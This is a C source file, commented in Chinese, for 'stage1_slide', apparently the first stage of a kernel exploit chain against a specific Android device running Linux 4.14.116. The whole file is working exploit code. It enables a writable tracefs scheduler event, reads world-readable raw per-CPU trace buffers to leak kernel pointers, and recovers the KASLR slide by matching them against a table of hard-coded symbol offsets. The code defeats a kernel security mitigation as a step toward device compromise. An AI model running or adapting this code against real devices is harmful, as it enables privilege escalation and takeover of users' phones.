/*
 * stage1_slide.c — NOH-AN01 (4.14.116) KASLR slide 泄漏（只读）
 *
 * 原理（2026-12-27 真机验证）：
 *   tracefs 的 sched_blocked_reason 事件本机可被 shell 使能（enable 0666），
 *   且 /sys/kernel/debug/tracing/per_cpu/cpuN/trace_pipe_raw 世界可读（0444）。
 *   该事件记录里有 `void *caller` 字段（内核代码地址，%pS 只显示符号名，
 *   但 raw buffer 里是未经格式化的 8 字节指针）。
 *   文本 trace 里则有 "caller=<name>+0x<off>/<size>"，与 raw 记录按 (cpu,pid,delay)
 *   可以一一配对 → 得到 (name, off, runtime caller address)。
 *   因为 slide 是 2MB 对齐（kaslr_early_init: mask 0x1fffe00000 / 0x1fc0000000），
 *   对每个候选 slide 求 sym_start(name) = caller - LINK - slide - off，
 *   要求所有记录一致、落在 .text 范围且 4 字节对齐 → 唯一确定 slide。
 *
 * 输出：slide、_text 运行时地址（0xffffff8008080000 + slide）。
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <time.h>
#include <errno.h>

#define LINK_BASE        0xffffff8008080000ULL
#define IMAGE_ETEXT      0x1e10000ULL    /* _etext, relative to _text */
#define SLIDE_LIMIT      (128ULL << 30)  /* slide < 128GB */
#define SLIDE_ALIGN      (2ULL << 20)
#define TR               "/sys/kernel/debug/tracing"

struct gpoint {
  char name[80];
  unsigned long long key;  /* caller - off (== LINK + slide + sym_start) */
  unsigned long off;
  unsigned long size;
  unsigned long long caller;
  int count;
  int pid;
  unsigned long long delay;
  int used;
};

static int wf(const char *path, const char *s) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  int r = write(fd, s, strlen(s));
  close(fd);
  return r;
}

static char *slurp(const char *path, size_t *out_len) {
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return NULL;
  size_t cap = 65536, len = 0;
  char *buf = malloc(cap);
  if (!buf) { close(fd); return NULL; }
  for (;;) {
    if (len + 4096 > cap) { cap *= 2; buf = realloc(buf, cap); if (!buf) { close(fd); return NULL; } }
    ssize_t n = read(fd, buf + len, cap - len - 1);
    if (n <= 0) break;
    len += (size_t)n;
    if (len > 8u << 20) break;
  }
  close(fd);
  buf[len] = 0;
  if (out_len) *out_len = len;
  return buf;
}

static int parse_text(char *text, struct gpoint *gp, int maxgp) {
  int n = 0;
  char *save = NULL;
  for (char *line = strtok_r(text, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
    char *p = strstr(line, "sched_blocked_reason: pid=");
    if (!p) continue;
    int pid = 0, iowait = 0;
    char name[80] = {0};
    unsigned long off = 0, size = 0;
    unsigned long long delay = 0;
    if (sscanf(p, "sched_blocked_reason: pid=%d iowait=%d caller=%79[^+]+0x%lx/%lx delay=%llu",
               &pid, &iowait, name, &off, &size, &delay) != 6)
      continue;
    if (n >= maxgp) break;
    gp[n].pid = pid; gp[n].off = off; gp[n].size = size; gp[n].delay = delay;
    gp[n].caller = 0; gp[n].key = 0; gp[n].count = 0; gp[n].used = 0;
    snprintf(gp[n].name, sizeof(gp[n].name), "%s", name);
    n++;
  }
  return n;
}

struct rawrec { int pid; unsigned long long caller; unsigned long long delay; };

static const struct { const char *name; unsigned long off; } known_syms[] = {
  {"worker_thread", 0x11e89c},
  {"rcu_gp_kthread", 0x1df024},
  {"wait_on_page_bit", 0x2e7bf0},
  {"SyS_mprotect", 0x364430},
  {"SyS_madvise", 0x3722e0},
  {"blk_execute_rq", 0x7b4f94},
  {"kbase_instr_hwcnt_wait_for_dump", 0xb41d2c},
  {"kbase_pm_protected_mode_disable", 0xb491c4},
  {"pm_schedule_suspend", 0xb6ee5c},
  {"rpm_resume", 0xb704d0},
  {"i2c_dw_xfer", 0xbdd858},
  {"binder_alloc_new_buf", 0x11066e8},
  {"hisi_adc_send_wait", 0x11f0fb0},
  {"hisi_mbox_task_send_sync", 0x11f1e78},
  {"hrtimer_nanosleep", 0x1f07cc},
  {"SyS_nanosleep", 0x1f08d8},
  {"pipe_read", 0x3d3194},
};
#define NKNOW (int)(sizeof(known_syms) / sizeof(known_syms[0]))

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  struct timespec ts = {0, 500 * 1000 * 1000};
  int rounds = 3;
  if (argc > 1) { double v = atof(argv[1]); ts.tv_sec = (time_t)v; ts.tv_nsec = (long)((v - ts.tv_sec) * 1e9); }
  if (argc > 2) rounds = atoi(argv[2]);

  static struct gpoint gp[2048];
  static struct rawrec rr[4096];
  int ngp = 0, nrr = 0;

  for (int round = 0; round < rounds; round++) {
    /* 1) 开事件、清缓冲、开 tracing */
    wf(TR "/tracing_on", "0\n");
    wf(TR "/trace", "\n");
    if (wf(TR "/events/sched/sched_blocked_reason/enable", "1\n") < 0) {
      printf("[-] cannot enable sched_blocked_reason: %s\n", strerror(errno));
      return 1;
    }
    wf(TR "/tracing_on", "1\n");
    nanosleep(&ts, NULL);
    wf(TR "/tracing_on", "0\n");
    wf(TR "/events/sched/sched_blocked_reason/enable", "0\n");

    /* 2) 读文本 trace */
    size_t tlen = 0;
    char *text = slurp(TR "/trace", &tlen);
    ngp = text ? parse_text(text, gp, 2048) : 0;
    free(text);

    /* 3) 读 per-cpu raw trace */
    nrr = 0;
    for (int c = 0; c < 16; c++) {
      char path[256];
      snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", c);
      int fd = open(path, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
      if (fd < 0) continue;
      /* 直接读该 cpu 的 raw（阻塞 read 已经被 O_NONBLOCK 避免） */
      size_t cap = 1 << 20, len = 0;
      char *buf = malloc(cap);
      while (buf && len + 4096 < cap) {
        ssize_t n = read(fd, buf + len, cap - len);
        if (n <= 0) break;
        len += (size_t)n;
      }
      close(fd);
      if (!buf || len < 44) { free(buf); continue; }
      int tmpfd = -1; (void)tmpfd;
      /* parse in memory */
      size_t i = 0;
      while (i + 44 <= len && nrr < 4096) {
        unsigned short t = (unsigned char)buf[i] | ((unsigned char)buf[i + 1] << 8);
        if (t == 51 && (unsigned char)buf[i + 2] < 0x40) {
          int pid; unsigned long long caller, delay;
          memcpy(&pid, buf + i + 8, 4);
          memcpy(&caller, buf + i + 16, 8);
          memcpy(&delay, buf + i + 32, 8);
          if (caller >= 0xffffff8000000000ULL && pid > 0 && pid < (1 << 22)) {
            rr[nrr].pid = pid; rr[nrr].caller = caller; rr[nrr].delay = delay;
            nrr++;
            i += 44;
            continue;
          }
        }
        i++;
      }
      free(buf);
    }
    printf("[*] round %d: text_records=%d raw_records=%d\n", round, ngp, nrr);
    if (ngp >= 1 && nrr >= 1) {
      /* 尝试配对（文本 delay = raw delay >> 10） */
      int matched = 0;
      for (int i = 0; i < ngp; i++) {
        for (int j = 0; j < nrr; j++) {
          if (rr[j].pid == gp[i].pid && (rr[j].delay >> 10) == gp[i].delay) {
            gp[i].caller = rr[j].caller;
            gp[i].key = rr[j].caller - gp[i].off;
            matched++;
            rr[j].pid = -1; /* 用掉 */
            break;
          }
        }
      }
      /* 同 name 的 key 必须一致（否则是配对错，丢弃） */
      int good = 0;
      for (int i = 0; i < ngp; i++) {
        if (!gp[i].caller) continue;
        int ok = 1;
        for (int j = i + 1; j < ngp; j++) {
          if (gp[j].caller && strcmp(gp[j].name, gp[i].name) == 0 && gp[j].key != gp[i].key) { ok = 0; break; }
        }
        if (ok) { gp[i].used = 1; good++; }
      }
      /* 投票选 slide：优先已知符号命中数、惩罚已知符号错位、再比有效记录数 */
      unsigned long long best_slide = ~0ULL; long long best_val = -1;
      int best_score = 0, best_kok = 0, best_kbad = 0;
      for (unsigned long long sl = 0; sl < SLIDE_LIMIT; sl += SLIDE_ALIGN) {
        int score = 0, kok = 0, kbad = 0;
        for (int i = 0; i < ngp; i++) {
          if (!gp[i].used) continue;
          unsigned long long sym = gp[i].key - LINK_BASE - sl;
          if (!(sym >= 0x1000 && sym < IMAGE_ETEXT && (sym & 3) == 0)) continue;
          score++;
          for (int k = 0; k < NKNOW; k++) {
            if (strcmp(known_syms[k].name, gp[i].name) == 0) {
              if (known_syms[k].off == sym) kok++; else kbad++;
              break;
            }
          }
        }
        /* 先看有没有已知符号错位（错位越少越好），再看命中数，再看有效记录数 */
        long long val = -(long long)kbad * 100000000LL + (long long)kok * 100000LL + score;
        if (val > best_val) { best_val = val; best_slide = sl; best_score = score; best_kok = kok; best_kbad = kbad; }
      }
      printf("[*] matched=%d valid=%d best_slide=0x%llx score=%d/%d known_ok=%d known_bad=%d\n",
             matched, good, best_slide, best_score, good, best_kok, best_kbad);
      if (best_score >= 1) {
        /* 打印各符号 */
        int shown = 0, known_ok = 0, known_bad = 0;
        for (int i = 0; i < ngp && shown < 24; i++) {
          if (!gp[i].used) continue;
          unsigned long long sym = gp[i].key - LINK_BASE - best_slide;
          if (sym < 0x1000 || sym >= IMAGE_ETEXT) continue;
          int dup = 0;
          for (int j = 0; j < i; j++)
            if (gp[j].used && strcmp(gp[j].name, gp[i].name) == 0) dup = 1;
          if (dup) continue;
          /* 已知符号校验 */
          const char *kn = "?";
          for (int k = 0; k < NKNOW; k++)
            if (strcmp(known_syms[k].name, gp[i].name) == 0) {
              if (known_syms[k].off == sym) { kn = "known-OK"; known_ok++; }
              else { kn = "known-MISMATCH"; known_bad++; }
            }
          printf("[*]   %-28s sym=%#llx off=%#lx size=%#lx caller=%#llx %s\n",
                 gp[i].name, sym, gp[i].off, gp[i].size, gp[i].caller, kn);
          shown++;
        }
        (void)known_ok; (void)known_bad;
        if (best_kok >= 1 && best_kbad == 0 && best_score >= 3) {
          printf("[+] slide=0x%llx image_text=0x%llx (%llu records, known_ok=%d bad=%d)\n",
                 best_slide, LINK_BASE + best_slide, (unsigned long long)best_score, known_ok, known_bad);
          return 0;
        }
        printf("[-] score too low (%d), retry\n", best_score);
      } else {
        printf("[-] no candidate matched, retry\n");
      }
    }
    wf(TR "/trace", "\n");
  }
  printf("[-] stage1_slide failed\n");
  return 2;
}
